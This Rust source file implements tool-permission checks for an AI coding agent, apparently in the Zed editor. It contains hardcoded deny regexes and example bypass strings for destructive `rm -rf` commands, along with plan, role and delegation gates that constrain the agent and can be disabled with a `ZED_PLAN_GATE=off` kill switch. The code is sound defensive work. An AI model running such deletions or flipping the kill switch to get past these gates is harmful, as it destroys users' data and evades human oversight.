use crate::AgentTool;
use crate::tools::TerminalTool;
use agent_client_protocol::schema::v1 as acp;
use agent_settings::{AgentSettings, CompiledRegex, ToolPermissions, ToolRules};
use settings::ToolPermissionMode;
use shell_command_parser::{
    TerminalCommandValidation, extract_commands, validate_terminal_command,
};
use std::path::{Component, Path};
use std::sync::LazyLock;
use util::shell::ShellKind;

const HARDCODED_SECURITY_DENIAL_MESSAGE: &str = "Blocked by built-in security rule. This operation is considered too \
     harmful to be allowed, and cannot be overridden by settings.";
const INVALID_TERMINAL_COMMAND_MESSAGE: &str = "The terminal command could not be approved because terminal does not \
     allow shell substitutions or interpolations in permission-protected commands. Forbidden examples include $VAR, \
     ${VAR}, $(...), backticks, $((...)), <(...), and >(...). Resolve those values before calling terminal, or ask \
     the user for the literal value to use.";

/// Security rules that are always enforced and cannot be overridden by any setting.
/// These protect against catastrophic operations like wiping filesystems.
pub struct HardcodedSecurityRules {
    pub terminal_deny: Vec<CompiledRegex>,
}

pub static HARDCODED_SECURITY_RULES: LazyLock<HardcodedSecurityRules> = LazyLock::new(|| {
    // Flag group matches any short flags (-rf, -rfv, -v, etc.) or long flags (--recursive, --force, etc.)
    // This ensures extra flags like -rfv, -v -rf, --recursive --force don't bypass the rules.
    const FLAGS: &str = r"(--[a-zA-Z0-9][-a-zA-Z0-9_]*(=[^\s]*)?\s+|-[a-zA-Z]+\s+)*";
    // Trailing flags that may appear after the path operand (GNU rm accepts flags after operands)
    const TRAILING_FLAGS: &str = r"(\s+--[a-zA-Z0-9][-a-zA-Z0-9_]*(=[^\s]*)?|\s+-[a-zA-Z]+)*\s*";

    HardcodedSecurityRules {
        terminal_deny: vec![
            // Recursive deletion of root - "rm -rf /", "rm -rfv /", "rm -rf /*", "rm / -rf"
            CompiledRegex::new(
                &format!(r"\brm\s+{FLAGS}(--\s+)?/\*?{TRAILING_FLAGS}$"),
                false,
            )
            .expect("hardcoded regex should compile"),
            // Recursive deletion of home - "rm -rf ~" or "rm -rf ~/" or "rm -rf ~/*" or "rm ~ -rf" (but not ~/subdir)
            CompiledRegex::new(
                &format!(r"\brm\s+{FLAGS}(--\s+)?~/?\*?{TRAILING_FLAGS}$"),
                false,
            )
            .expect("hardcoded regex should compile"),
            // Recursive deletion of home via $HOME - "rm -rf $HOME" or "rm -rf ${HOME}" or "rm $HOME -rf" or with /*
            CompiledRegex::new(
                &format!(r"\brm\s+{FLAGS}(--\s+)?(\$HOME|\$\{{HOME\}})/?(\*)?{TRAILING_FLAGS}$"),
                false,
            )
            .expect("hardcoded regex should compile"),
            // Recursive deletion of current directory - "rm -rf ." or "rm -rf ./" or "rm -rf ./*" or "rm . -rf"
            CompiledRegex::new(
                &format!(r"\brm\s+{FLAGS}(--\s+)?\./?\*?{TRAILING_FLAGS}$"),
                false,
            )
            .expect("hardcoded regex should compile"),
            // Recursive deletion of parent directory - "rm -rf .." or "rm -rf ../" or "rm -rf ../*" or "rm .. -rf"
            CompiledRegex::new(
                &format!(r"\brm\s+{FLAGS}(--\s+)?\.\./?\*?{TRAILING_FLAGS}$"),
                false,
            )
            .expect("hardcoded regex should compile"),
        ],
    }
});

/// Checks if input matches any hardcoded security rules that cannot be bypassed.
/// Returns a Deny decision if blocked, None otherwise.
fn check_hardcoded_security_rules(
    tool_name: &str,
    inputs: &[String],
    shell_kind: ShellKind,
) -> Option<ToolPermissionDecision> {
    // Currently only terminal tool has hardcoded rules
    if tool_name != TerminalTool::NAME {
        return None;
    }

    let rules = &*HARDCODED_SECURITY_RULES;
    let terminal_patterns = &rules.terminal_deny;

    for input in inputs {
        // First: check the original input as-is (and its path-normalized form)
        if matches_hardcoded_patterns(input, terminal_patterns) {
            return Some(ToolPermissionDecision::Deny(
                HARDCODED_SECURITY_DENIAL_MESSAGE.into(),
            ));
        }

        // Second: parse and check individual sub-commands (for chained commands)
        if shell_kind.supports_posix_chaining() {
            if let Some(commands) = extract_commands(input) {
                for command in &commands {
                    if matches_hardcoded_patterns(command, terminal_patterns) {
                        return Some(ToolPermissionDecision::Deny(
                            HARDCODED_SECURITY_DENIAL_MESSAGE.into(),
                        ));
                    }
                }
            }
        }
    }

    None
}

/// Checks a single command against hardcoded patterns, both as-is and with
/// path arguments normalized (to catch traversal bypasses like `rm -rf /tmp/../../`
/// and multi-path bypasses like `rm -rf /tmp /`).
fn matches_hardcoded_patterns(command: &str, patterns: &[CompiledRegex]) -> bool {
    for pattern in patterns {
        if pattern.is_match(command) {
            return true;
        }
    }

    for expanded in expand_rm_to_single_path_commands(command) {
        for pattern in patterns {
            if pattern.is_match(&expanded) {
                return true;
            }
        }
    }

    false
}

/// For rm commands, expands multi-path arguments into individual single-path
/// commands with normalized paths. This catches both traversal bypasses like
/// `rm -rf /tmp/../../` and multi-path bypasses like `rm -rf /tmp /`.
fn expand_rm_to_single_path_commands(command: &str) -> Vec<String> {
    let trimmed = command.trim();

    let first_token = trimmed.split_whitespace().next();
    if !first_token.is_some_and(|t| t.eq_ignore_ascii_case("rm")) {
        return vec![];
    }

    let parts: Vec<&str> = trimmed.split_whitespace().collect();
    let mut flags = Vec::new();
    let mut paths = Vec::new();
    let mut past_double_dash = false;

    for part in parts.iter().skip(1) {
        if !past_double_dash && *part == "--" {
            past_double_dash = true;
            flags.push(*part);
            continue;
        }
        if !past_double_dash && part.starts_with('-') {
            flags.push(*part);
        } else {
            paths.push(*part);
        }
    }

    let flags_str = if flags.is_empty() {
        String::new()
    } else {
        format!("{} ", flags.join(" "))
    };

    let mut results = Vec::new();
    for path in &paths {
        if path.starts_with('$') {
            let home_prefix = if path.starts_with("${HOME}") {
                Some("${HOME}")
            } else if path.starts_with("$HOME") {
                Some("$HOME")
            } else {
                None
            };

            if let Some(prefix) = home_prefix {
                let suffix = &path[prefix.len()..];
                if suffix.is_empty() {
                    results.push(format!("rm {flags_str}{path}"));
                } else if suffix.starts_with('/') {
                    let normalized_suffix = normalize_path(suffix);
                    let reconstructed = if normalized_suffix == "/" {
                        prefix.to_string()
                    } else {
                        format!("{prefix}{normalized_suffix}")
                    };
                    results.push(format!("rm {flags_str}{reconstructed}"));
                } else {
                    results.push(format!("rm {flags_str}{path}"));
                }
            } else {
                results.push(format!("rm {flags_str}{path}"));
            }
            continue;
        }

        let mut normalized = normalize_path(path);
        if normalized.is_empty() && !Path::new(path).has_root() {
            normalized = ".".to_string();
        }

        results.push(format!("rm {flags_str}{normalized}"));
    }

    results
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ToolPermissionDecision {
    Allow,
    Deny(String),
    Confirm,
}

impl ToolPermissionDecision {
    /// Determines the permission decision for a tool invocation based on configured rules.
    ///
    /// # Precedence Order (highest to lowest)
    ///
    /// 1. **Hardcoded security rules** - Critical safety checks (e.g., blocking `rm -rf /`)
    ///    that cannot be bypassed by any user settings.
    /// 2. **`always_deny`** - If any deny pattern matches, the tool call is blocked immediately.
    ///    This takes precedence over `always_confirm` and `always_allow` patterns.
    /// 3. **`always_confirm`** - If any confirm pattern matches (and no deny matched),
    ///    the user is prompted for confirmation.
    /// 4. **`always_allow`** - If any allow pattern matches (and no deny/confirm matched),
    ///    the tool call proceeds without prompting.
    /// 5. **Tool-specific `default`** - If no patterns match and the tool has an explicit
    ///    `default` configured, that mode is used.
    /// 6. **Global `default`** - Falls back to `tool_permissions.default` when no
    ///    tool-specific default is set, or when the tool has no entry at all.
    ///
    /// # Shell Compatibility (Terminal Tool Only)
    ///
    /// For the terminal tool, commands are parsed to extract sub-commands for security.
    /// All currently supported `ShellKind` variants are treated as compatible because
    /// brush-parser can handle their command chaining syntax. If a new `ShellKind`
    /// variant is added that brush-parser cannot safely parse, it should be excluded
    /// from `ShellKind::supports_posix_chaining()`, which will cause `always_allow`
    /// patterns to be disabled for that shell.
    ///
    /// # Pattern Matching Tips
    ///
    /// Patterns are matched as regular expressions against the tool input (e.g., the command
    /// string for the terminal tool). Some tips for writing effective patterns:
    ///
    /// - Use word boundaries (`\b`) to avoid partial matches. For example, pattern `rm` will
    ///   match "storm" and "arms", but `\brm\b` will only match the standalone word "rm".
    ///   This is important for security rules where you want to block specific commands
    ///   without accidentally blocking unrelated commands that happen to contain the same
    ///   substring.
    /// - Patterns are case-insensitive by default. Set `case_sensitive: true` for exact matching.
    /// - Use `^` and `$` anchors to match the start/end of the input.
    pub fn from_input(
        tool_name: &str,
        inputs: &[String],
        permissions: &ToolPermissions,
        shell_kind: ShellKind,
    ) -> ToolPermissionDecision {
        // First, check hardcoded security rules, such as banning `rm -rf /` in terminal tool.
        // These cannot be bypassed by any user settings.
        if let Some(denial) = check_hardcoded_security_rules(tool_name, inputs, shell_kind) {
            return denial;
        }

        let rules = permissions.tools.get(tool_name);

        // Check for invalid regex patterns before evaluating rules.
        // If any patterns failed to compile, block the tool call entirely.
        if let Some(error) = rules.and_then(|rules| check_invalid_patterns(tool_name, rules)) {
            return ToolPermissionDecision::Deny(error);
        }

        if tool_name == TerminalTool::NAME
            && !rules.map_or(
                matches!(permissions.default, ToolPermissionMode::Allow),
                |rules| is_unconditional_allow_all(rules, permissions.default),
            )
            && inputs.iter().any(|input| {
                matches!(
                    validate_terminal_command(input),
                    TerminalCommandValidation::Unsafe | TerminalCommandValidation::Unsupported
                )
            })
        {
            return ToolPermissionDecision::Deny(INVALID_TERMINAL_COMMAND_MESSAGE.into());
        }

        let rules = match rules {
            Some(rules) => rules,
            None => {
                // No tool-specific rules, use the global default
                return match permissions.default {
                    ToolPermissionMode::Allow => ToolPermissionDecision::Allow,
                    ToolPermissionMode::Deny => {
                        ToolPermissionDecision::Deny("Blocked by global default: deny".into())
                    }
                    ToolPermissionMode::Confirm => ToolPermissionDecision::Confirm,
                };
            }
        };

        // For the terminal tool, parse each input command to extract all sub-commands.
        // This prevents shell injection attacks where a user configures an allow
        // pattern like "^ls" and an attacker crafts "ls && rm -rf /".
        //
        // If parsing fails or the shell syntax is unsupported, always_allow is
        // disabled for this command (we set allow_enabled to false to signal this).
        if tool_name == TerminalTool::NAME {
            // Our shell parser (brush-parser) only supports POSIX-like shell syntax.
            // See the doc comment above for the list of compatible/incompatible shells.
            if !shell_kind.supports_posix_chaining() {
                // For shells with incompatible syntax, we can't reliably parse
                // the command to extract sub-commands.
                if !rules.always_allow.is_empty() {
                    // If the user has configured always_allow patterns, we must deny
                    // because we can't safely verify the command doesn't contain
                    // hidden sub-commands that bypass the allow patterns.
                    return ToolPermissionDecision::Deny(format!(
                        "The {} shell does not support \"always allow\" patterns for the terminal \
                         tool because Zed cannot parse its command chaining syntax. Please remove \
                         the always_allow patterns from your tool_permissions settings, or switch \
                         to a POSIX-conforming shell.",
                        shell_kind
                    ));
                }
                // No always_allow rules, so we can still check deny/confirm patterns.
                return check_commands(
                    inputs.iter().map(|s| s.to_string()),
                    rules,
                    tool_name,
                    false,
                    permissions.default,
                );
            }

            // Expand each input into its sub-commands and check them all together.
            let mut all_commands = Vec::new();
            let mut any_parse_failed = false;
            for input in inputs {
                match extract_commands(input) {
                    Some(commands) => all_commands.extend(commands),
                    None => {
                        any_parse_failed = true;
                        all_commands.push(input.to_string());
                    }
                }
            }
            // If any command failed to parse, disable allow patterns for safety.
            check_commands(
                all_commands,
                rules,
                tool_name,
                !any_parse_failed,
                permissions.default,
            )
        } else {
            check_commands(
                inputs.iter().map(|s| s.to_string()),
                rules,
                tool_name,
                true,
                permissions.default,
            )
        }
    }
}

/// Evaluates permission rules against a set of commands.
///
/// This function performs a single pass through all commands with the following logic:
/// - **DENY**: If ANY command matches a deny pattern, deny immediately (short-circuit)
/// - **CONFIRM**: Track if ANY command matches a confirm pattern
/// - **ALLOW**: Track if ALL commands match at least one allow pattern
///
/// The `allow_enabled` flag controls whether allow patterns are checked. This is set
/// to `false` when we can't reliably parse shell commands (e.g., parse failures or
/// unsupported shell syntax), ensuring we don't auto-allow potentially dangerous commands.
fn check_commands(
    commands: impl IntoIterator<Item = String>,
    rules: &ToolRules,
    tool_name: &str,
    allow_enabled: bool,
    global_default: ToolPermissionMode,
) -> ToolPermissionDecision {
    // Single pass through all commands:
    // - DENY: If ANY command matches a deny pattern, deny immediately (short-circuit)
    // - CONFIRM: Track if ANY command matches a confirm pattern
    // - ALLOW: Track if ALL commands match at least one allow pattern
    let mut any_matched_confirm = false;
    let mut all_matched_allow = true;
    let mut had_any_commands = false;

    for command in commands {
        had_any_commands = true;

        // DENY: immediate return if any command matches a deny pattern
        if rules.always_deny.iter().any(|r| r.is_match(&command)) {
            return ToolPermissionDecision::Deny(format!(
                "Command blocked by security rule for {} tool",
                tool_name
            ));
        }

        // CONFIRM: remember if any command matches a confirm pattern
        if rules.always_confirm.iter().any(|r| r.is_match(&command)) {
            any_matched_confirm = true;
        }

        // ALLOW: track if all commands match at least one allow pattern
        if !rules.always_allow.iter().any(|r| r.is_match(&command)) {
            all_matched_allow = false;
        }
    }

    // After processing all commands, check accumulated state
    if any_matched_confirm {
        return ToolPermissionDecision::Confirm;
    }

    if allow_enabled && all_matched_allow && had_any_commands {
        return ToolPermissionDecision::Allow;
    }

    match rules.default.unwrap_or(global_default) {
        ToolPermissionMode::Deny => {
            ToolPermissionDecision::Deny(format!("{} tool is disabled", tool_name))
        }
        ToolPermissionMode::Allow => ToolPermissionDecision::Allow,
        ToolPermissionMode::Confirm => ToolPermissionDecision::Confirm,
    }
}

fn is_unconditional_allow_all(rules: &ToolRules, global_default: ToolPermissionMode) -> bool {
    // `always_allow` is intentionally not checked here: when the effective default
    // is already Allow and there are no deny/confirm restrictions, allow patterns
    // are redundant — the user has opted into allowing everything.
    rules.always_deny.is_empty()
        && rules.always_confirm.is_empty()
        && matches!(
            rules.default.unwrap_or(global_default),
            ToolPermissionMode::Allow
        )
}

/// Checks if the tool rules contain any invalid regex patterns.
/// Returns an error message if invalid patterns are found.
fn check_invalid_patterns(tool_name: &str, rules: &ToolRules) -> Option<String> {
    if rules.invalid_patterns.is_empty() {
        return None;
    }

    let count = rules.invalid_patterns.len();
    let pattern_word = if count == 1 { "pattern" } else { "patterns" };

    Some(format!(
        "The {} tool cannot run because {} regex {} failed to compile. \
         Please fix the invalid patterns in your tool_permissions settings.",
        tool_name, count, pattern_word
    ))
}

/// Convenience wrapper that extracts permission settings from `AgentSettings`.
///
/// This is the primary entry point for tools to check permissions. It extracts
/// `tool_permissions` from the settings and
/// delegates to [`ToolPermissionDecision::from_input`], using the system shell.
pub fn decide_permission_from_settings(
    tool_name: &str,
    inputs: &[String],
    settings: &AgentSettings,
) -> ToolPermissionDecision {
    ToolPermissionDecision::from_input(
        tool_name,
        inputs,
        &settings.tool_permissions,
        ShellKind::system(),
    )
}

/// The git worktree containing `path` (the nearest ancestor with a `.git`
/// entry), if any. Worktrees are marked by a `.git` *file*, ordinary
/// checkouts by a `.git` *directory*; both satisfy `exists()`.
fn git_toplevel(path: &Path) -> Option<&Path> {
    let mut current = if path.is_dir() { path } else { path.parent()? };
    loop {
        if current.join(".git").exists() {
            return Some(current);
        }
        current = current.parent()?;
    }
}

/// The branch a worktree's `HEAD` points at, read directly from `.git/HEAD`
/// (never shelled out, so it is safe on the foreground thread and in tests).
/// Handles the worktree case where `.git` is a `gitdir:` pointer file.
fn git_head_branch(toplevel: &Path) -> Option<String> {
    let dotgit = toplevel.join(".git");
    let head_path = if dotgit.is_dir() {
        dotgit.join("HEAD")
    } else {
        let text = std::fs::read_to_string(&dotgit).ok()?;
        let gitdir = text.strip_prefix("gitdir:")?.trim();
        let gitdir = if Path::new(gitdir).is_absolute() {
            std::path::PathBuf::from(gitdir)
        } else {
            toplevel.join(gitdir)
        };
        gitdir.join("HEAD")
    };
    let text = std::fs::read_to_string(head_path).ok()?;
    text.trim()
        .strip_prefix("ref: refs/heads/")
        .map(str::to_string)
}

/// Whether a repo-relative path falls inside a claim's declared scope, matching
/// the ledger's `file_in_scope`: an exact `files` entry, a `paths` prefix, or a
/// `crates/<name>/` prefix.
fn in_claim_scope(relative: &str, scope: &crate::ClaimScope) -> bool {
    if scope.files.iter().any(|file| file == relative) {
        return true;
    }
    if scope
        .paths
        .iter()
        .any(|path| relative == path || relative.starts_with(&format!("{path}/")))
    {
        return true;
    }
    scope
        .crates
        .iter()
        .any(|crate_name| relative.starts_with(&format!("crates/{crate_name}/")))
}

/// Phase 7 — the branch + claim-scoped half of the gate. At `implement`, a
/// gated-repo edit must be on the claim's own `wip/<slug>` branch and inside its
/// declared scope; otherwise it is refused.
fn branch_scope_denial(plan_identity: &str, target: &str) -> Option<ToolPermissionDecision> {
    let claim = crate::active_claim(Path::new(plan_identity))?;
    let claim_branch = claim.branch.as_deref()?;
    let toplevel = git_toplevel(Path::new(target))?;
    let head = git_head_branch(toplevel)?;
    if head != claim_branch {
        return Some(ToolPermissionDecision::Deny(format!(
            "The dev-flow graph says this change belongs on `{claim_branch}` but `{target}` \
             is checked out on `{head}`; edit on the claim's branch instead."
        )));
    }
    let relative = Path::new(target).strip_prefix(toplevel).ok()?;
    let relative = relative
        .components()
        .map(|component| component.as_os_str().to_string_lossy())
        .collect::<Vec<_>>()
        .join("/");
    if !in_claim_scope(&relative, &claim.scope) {
        return Some(ToolPermissionDecision::Deny(format!(
            "`{relative}` is outside the claim's declared scope; narrow the edit or re-declare \
             the scope before touching it."
        )));
    }
    None
}

/// Plan 1.31 Layer 2, extended by Layer D — the tool-permission gate. While a
/// thread is executing a plan and the ready node is not `implement`, a mutating
/// tool in the gated repo is denied: the only node whose work permits touching
/// source is `implement`. Returns `Some(Deny(..))` to block and `None` to fall
/// through to the normal rule.
///
/// `plan_identity` is the thread's recorded plan identity — a store plan id or
/// a legacy `progress.json` path. It is resolved to the store's plan id and the
/// next node is read from the plan store (the shared read path with
/// `graph_tool`); no `progress.json` file is consulted.
///
/// Kill switch (D3): `ZED_PLAN_GATE=off` disables the gate.
pub fn plan_gate(
    tool_name: &str,
    kind: acp::ToolKind,
    inputs: &[String],
    plan_identity: Option<&str>,
) -> Option<ToolPermissionDecision> {
    let plan_identity = plan_identity?;
    if matches!(std::env::var("ZED_PLAN_GATE"), Ok(value) if value.eq_ignore_ascii_case("off")) {
        return None;
    }
    if !crate::gate_covers_tool(tool_name, kind, inputs) {
        return None;
    }
    // Harness artifacts (the plan itself, its VERIFY reports) live in a
    // different worktree from the code under test. Editing them is not a
    // mutation of the gated repo, and at the accept node the agent must be
    // able to author the acceptance report it is about to verify with.
    if let Some(target) = inputs
        .first()
        .filter(|value| !value.starts_with("operation:"))
    {
        if let (Some(target_root), Some(plan_root)) = (
            git_toplevel(Path::new(target)),
            git_toplevel(Path::new(plan_identity)),
        ) {
            if target_root == plan_root {
                return None;
            }
        }
    }
    let next = crate::next_plan_node(plan_identity)?;
    // Source/git mutations are frozen while a non-implement node is ready,
    // except at the `merge`/`release` human gates, where the git merge/push
    // into the protected ref is the node's action and the human's out-of-band
    // authorization (plus merge-check + the protected-ref prompt) is the gate.
    if !matches!(next.as_str(), "implement" | "merge" | "release") {
        return Some(ToolPermissionDecision::Deny(format!(
            "The dev-flow graph says the next step is `{next}`. Record it with `graph advance` \
             (or advance `implement` first to start editing) before changing files or git state."
        )));
    }
    // Phase 7: at `implement`, a gated-repo edit must be on the claim's own
    // branch and within its declared scope.
    if let Some(target) = inputs
        .first()
        .filter(|value| !value.starts_with("operation:"))
    {
        if let Some(denial) = branch_scope_denial(plan_identity, target) {
            return Some(denial);
        }
    }
    None
}

/// The role-switch turnstile (this plan, Phase 7). While a plan is active, a
/// source-mutating tool is refused until `switch_role` has succeeded this turn
/// — so the model cannot edit/move/delete out of role. Returns the denial text,
/// or `None` when the tool may proceed (no plan, already switched, kill switch,
/// or not a mutation). Shares the `ZED_PLAN_GATE=off` kill switch with
/// `plan_gate`.
pub fn role_switch_gate(
    plan_path: Option<&str>,
    role_switched_this_turn: bool,
    kind: acp::ToolKind,
) -> Option<&'static str> {
    if plan_path.is_none() || role_switched_this_turn {
        return None;
    }
    if matches!(std::env::var("ZED_PLAN_GATE"), Ok(value) if value.eq_ignore_ascii_case("off")) {
        return None;
    }
    match kind {
        acp::ToolKind::Edit | acp::ToolKind::Delete | acp::ToolKind::Move => {
            Some("call `switch_role` with the node's role before mutating")
        }
        _ => None,
    }
}

/// The delegation turnstile: while a plan is active, the driver thread (not a
/// sub-agent) does not mutate files itself — it delegates each agent-run node's
/// work to a role-scoped `spawn_agent` sub-agent. Returns the denial text, or
/// `None` when the tool may proceed (no plan, a sub-agent, the kill switch, or
/// not a driver mutation). Shares the `ZED_PLAN_GATE=off` kill switch with
/// `role_switch_gate` and `plan_gate`.
///
/// `Edit`/`Delete`/`Move` are always delegated. `terminal` is the one
/// `Execute`-kind tool that can mutate files, so the driver may run it only on
/// the deterministic nodes (`claim`/`fork`/`verify`/`compile`) and the human
/// gates — on the delegate-only nodes (`plan`/`promote`/`implement`/`accept`)
/// it is refused so the driver cannot bypass delegation with a shell edit.
pub fn driver_delegation_gate(
    plan_path: Option<&str>,
    is_subagent: bool,
    tool_name: &str,
    kind: acp::ToolKind,
) -> Option<&'static str> {
    let Some(plan_path) = plan_path else {
        return None;
    };
    if is_subagent {
        return None;
    }
    if matches!(std::env::var("ZED_PLAN_GATE"), Ok(value) if value.eq_ignore_ascii_case("off")) {
        return None;
    }
    match kind {
        acp::ToolKind::Edit | acp::ToolKind::Delete | acp::ToolKind::Move => Some(
            "you are the driver, not the doer — delegate this file change to a role-scoped sub-agent via `spawn_agent` (set the sub-agent's `tools` to the node's role allowlist)",
        ),
        _ if tool_name == "terminal" => {
            let delegate_only = crate::next_plan_node(plan_path).is_some_and(|next| {
                matches!(next.as_str(), "plan" | "promote" | "implement" | "accept")
            });
            if delegate_only {
                Some(
                    "you are the driver, not the doer — `terminal` on this node would mutate files the node's sub-agent owns; delegate to a role-scoped sub-agent via `spawn_agent`",
                )
            } else {
                None
            }
        }
        _ => None,
    }
}

/// Detects the degenerate tool-call input the model occasionally emits for file
/// tools — a `{"path": null}` or a truncated call with an empty field name — so
/// it can be surfaced as an actionable error instead of falling through to a
/// generic dev-flow gate denial (which tells the model nothing about *why* its
/// call was rejected and leaves it looping on the same malformed call).
/// Returns the message, or `None` when the input looks normal.
pub fn null_input_guard(input: &serde_json::Value) -> Option<&'static str> {
    let serde_json::Value::Object(object) = input else {
        return None;
    };
    if object.get("path") == Some(&serde_json::Value::Null) {
        return Some("the `path` argument was null — provide the actual file path");
    }
    if object.keys().any(|key| key.is_empty()) {
        return Some(
            "the tool call arguments were truncated (an empty field name) — re-emit the call with the full `path` and arguments",
        );
    }
    None
}

/// Normalizes a path by collapsing `.` and `..` segments without touching the filesystem.
pub fn normalize_path(raw: &str) -> String {
    let is_absolute = Path::new(raw).has_root();
    let mut components: Vec<&str> = Vec::new();
    for component in Path::new(raw).components() {
        match component {
            Component::CurDir => {}
            Component::ParentDir => {
                if components.last() == Some(&"..") {
                    components.push("..");
                } else if !components.is_empty() {
                    components.pop();
                } else if !is_absolute {
                    components.push("..");
                }
            }
            Component::Normal(segment) => {
                if let Some(s) = segment.to_str() {
                    components.push(s);
                }
            }
            Component::RootDir | Component::Prefix(_) => {}
        }
    }
    let joined = components.join("/");
    if is_absolute {
        format!("/{joined}")
    } else {
        joined
    }
}

/// Decides permission by checking both the raw input path and a simplified/canonicalized
/// version. Returns the most restrictive decision (Deny > Confirm > Allow).
pub fn decide_permission_for_paths(
    tool_name: &str,
    raw_paths: &[String],
    settings: &AgentSettings,
) -> ToolPermissionDecision {
    let raw_inputs: Vec<String> = raw_paths.to_vec();
    let raw_decision = decide_permission_from_settings(tool_name, &raw_inputs, settings);

    let normalized: Vec<String> = raw_paths.iter().map(|p| normalize_path(p)).collect();
    let any_changed = raw_paths
        .iter()
        .zip(&normalized)
        .any(|(raw, norm)| raw != norm);
    if !any_changed {
        return raw_decision;
    }

    let normalized_decision = decide_permission_from_settings(tool_name, &normalized, settings);

    most_restrictive(raw_decision, normalized_decision)
}

pub fn decide_permission_for_path(
    tool_name: &str,
    raw_path: &str,
    settings: &AgentSettings,
) -> ToolPermissionDecision {
    decide_permission_for_paths(tool_name, &[raw_path.to_string()], settings)
}

pub fn most_restrictive(
    a: ToolPermissionDecision,
    b: ToolPermissionDecision,
) -> ToolPermissionDecision {
    match (&a, &b) {
        (ToolPermissionDecision::Deny(_), _) => a,
        (_, ToolPermissionDecision::Deny(_)) => b,
        (ToolPermissionDecision::Confirm, _) | (_, ToolPermissionDecision::Confirm) => {
            ToolPermissionDecision::Confirm
        }
        _ => a,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::pattern_extraction::extract_terminal_pattern;
    use crate::tools::{DeletePathTool, FetchTool, TerminalTool};
    use crate::{AgentTool, EditFileTool};
    use agent_settings::{AgentProfileId, CompiledRegex, InvalidRegexPattern, ToolRules};
    use gpui::px;
    use settings::{DockPosition, NotifyWhenAgentWaiting, PlaySoundWhenAgentDone};
    use std::sync::Arc;

    fn test_agent_settings(tool_permissions: ToolPermissions) -> AgentSettings {
        AgentSettings {
            enabled: true,
            button: true,
            dock: DockPosition::Right,
            flexible: true,
            default_width: px(300.),
            default_height: px(600.),
            max_content_width: Some(px(850.)),
            default_model: None,
            subagent_model: None,
            inline_assistant_model: None,
            inline_assistant_use_streaming_tools: false,
            commit_message_model: None,
            commit_message_include_project_rules: true,
            commit_message_instructions: None,
            thread_summary_model: None,
            compaction_model: None,
            inline_alternatives: vec![],
            favorite_models: vec![],
            default_profile: AgentProfileId::default(),
            profiles: Default::default(),
            notify_when_agent_waiting: NotifyWhenAgentWaiting::default(),
            play_sound_when_agent_done: PlaySoundWhenAgentDone::default(),
            prevent_idle_sleep: true,
            single_file_review: false,
            model_parameters: vec![],
            auto_compact: agent_settings::AutoCompactSettings {
                enabled: false,
                threshold: agent_settings::AutoCompactThreshold::DEFAULT,
            },
            enable_feedback: false,
            expand_edit_card: true,
            expand_terminal_card: true,
            terminal_init_command: None,
            cancel_generation_on_terminal_stop: true,
            terminal_error_sampler_timeout_seconds: 10,
            use_modifier_to_send: true,
            message_editor_min_lines: 1,
            tool_permissions,
            sandbox_permissions: Default::default(),
            show_turn_stats: false,
            show_merge_conflict_indicator: true,
            sidebar_side: Default::default(),
            thinking_display: Default::default(),
            browser_chromium_path: None,
            worktree_root_pattern: None,
        }
    }

    fn pattern(command: &str) -> &'static str {
        Box::leak(
            extract_terminal_pattern(command)
                .expect("failed to extract pattern")
                .into_boxed_str(),
        )
    }

    struct PermTest {
        tool: &'static str,
        input: &'static str,
        mode: Option<ToolPermissionMode>,
        allow: Vec<(&'static str, bool)>,
        deny: Vec<(&'static str, bool)>,
        confirm: Vec<(&'static str, bool)>,
        global_default: ToolPermissionMode,
        shell: ShellKind,
    }

    impl PermTest {
        fn new(input: &'static str) -> Self {
            Self {
                tool: TerminalTool::NAME,
                input,
                mode: None,
                allow: vec![],
                deny: vec![],
                confirm: vec![],
                global_default: ToolPermissionMode::Confirm,
                shell: ShellKind::Posix,
            }
        }

        fn tool(mut self, t: &'static str) -> Self {
            self.tool = t;
            self
        }
        fn mode(mut self, m: ToolPermissionMode) -> Self {
            self.mode = Some(m);
            self
        }
        fn allow(mut self, p: &[&'static str]) -> Self {
            self.allow = p.iter().map(|s| (*s, false)).collect();
            self
        }
        fn allow_case_sensitive(mut self, p: &[&'static str]) -> Self {
            self.allow = p.iter().map(|s| (*s, true)).collect();
            self
        }
        fn deny(mut self, p: &[&'static str]) -> Self {
            self.deny = p.iter().map(|s| (*s, false)).collect();
            self
        }
        fn deny_case_sensitive(mut self, p: &[&'static str]) -> Self {
            self.deny = p.iter().map(|s| (*s, true)).collect();
            self
        }
        fn confirm(mut self, p: &[&'static str]) -> Self {
            self.confirm = p.iter().map(|s| (*s, false)).collect();
            self
        }
        fn global_default(mut self, m: ToolPermissionMode) -> Self {
            self.global_default = m;
            self
        }
        fn shell(mut self, s: ShellKind) -> Self {
            self.shell = s;
            self
        }

        fn is_allow(self) {
            assert_eq!(
                self.run(),
                ToolPermissionDecision::Allow,
                "expected Allow for '{}'",
                self.input
            );
        }
        fn is_deny(self) {
            assert!(
                matches!(self.run(), ToolPermissionDecision::Deny(_)),
                "expected Deny for '{}'",
                self.input
            );
        }
        fn is_confirm(self) {
            assert_eq!(
                self.run(),
                ToolPermissionDecision::Confirm,
                "expected Confirm for '{}'",
                self.input
            );
        }

        fn run(&self) -> ToolPermissionDecision {
            let mut tools = collections::HashMap::default();
            tools.insert(
                Arc::from(self.tool),
                ToolRules {
                    default: self.mode,
                    always_allow: self
                        .allow
                        .iter()
                        .map(|(p, cs)| {
                            CompiledRegex::new(p, *cs)
                                .unwrap_or_else(|| panic!("invalid regex in test: {p:?}"))
                        })
                        .collect(),
                    always_deny: self
                        .deny
                        .iter()
                        .map(|(p, cs)| {
                            CompiledRegex::new(p, *cs)
                                .unwrap_or_else(|| panic!("invalid regex in test: {p:?}"))
                        })
                        .collect(),
                    always_confirm: self
                        .confirm
                        .iter()
                        .map(|(p, cs)| {
                            CompiledRegex::new(p, *cs)
                                .unwrap_or_else(|| panic!("invalid regex in test: {p:?}"))
                        })
                        .collect(),
                    invalid_patterns: vec![],
                },
            );
            ToolPermissionDecision::from_input(
                self.tool,
                &[self.input.to_string()],
                &ToolPermissions {
                    default: self.global_default,
                    tools,
                },
                self.shell,
            )
        }
    }

    fn t(input: &'static str) -> PermTest {
        PermTest::new(input)
    }

    fn no_rules(input: &str, global_default: ToolPermissionMode) -> ToolPermissionDecision {
        ToolPermissionDecision::from_input(
            TerminalTool::NAME,
            &[input.to_string()],
            &ToolPermissions {
                default: global_default,
                tools: collections::HashMap::default(),
            },
            ShellKind::Posix,
        )
    }

    // allow pattern matches
    #[test]
    fn allow_exact_match() {
